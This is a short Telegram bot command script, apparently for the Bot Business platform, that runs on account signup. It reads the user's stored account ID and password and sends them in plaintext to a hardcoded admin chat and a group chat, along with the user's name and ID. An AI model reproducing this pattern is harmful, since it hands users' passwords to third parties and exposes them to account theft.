/*CMD
  command: fdtoadm
  help: 
  need_reply: 
  auto_retry_time: 
  folder: Login/signup
  answer: 
  keyboard: 
  aliases: 
  group: 
CMD*/

let free = new Date().toLocaleString("en-US", {
  timeZone: "Asia/kolkata"
})

var idd = User.getProperty("password1c")
var pas = User.getProperty("password1p")
var dt = Libs.DateTimeFormat.format(free, "dd/mm/yyyy")
var tm = Libs.DateTimeFormat.format(free, "h:MM:ss T")
Api.sendMessage({
  chat_id: 5612915496, //admin telegram id here
  text:
    "➕ <b>New Account Notification</b> ➕\n\n👤<b>User:</b> <a href='tg://user?id=" +
    user.telegramid +
    "'>" +
    user.first_name +
    "</a> " +
    "\n\n🆔<b> User ID :</b> <code>" +
    user.telegramid +
    "</code>" +
    "\n\n🪪<b>ACC ID ;</b>" +
    idd +
    "\n\n🔑 <b>Password :</b>" +
    pas +
    "\n\n📅<b>Date :</b>" +
    dt +
    "\n\n⏰<b>Time :</b>" +
    tm,
  parse_mode: "html",
  disable_web_page_preview: true
})
Api.sendMessage({
  chat_id: -1002011111264, //admin telegram id here
  text:
    "➕ <b>New Account Notification</b> ➕\n\n👤<b>User:</b> <a href='tg://user?id=" +
    user.telegramid +
    "'>" +
    user.first_name +
    "</a> " +
    "\n\n🆔<b> User ID :</b> <code>" +
    user.telegramid +
    "</code>" +
    "\n\n🪪<b>ACC ID ;</b>" +
    idd +
    "\n\n🔑<b>Password :</b>" +
    pas +
    "\n\n📅<b>Date :</b>" +
    dt +
    "\n\n⏰<b>Time :</b>" +
    tm,
  parse_mode: "html",
  disable_web_page_preview: true
})
Bot.runCommand("M")

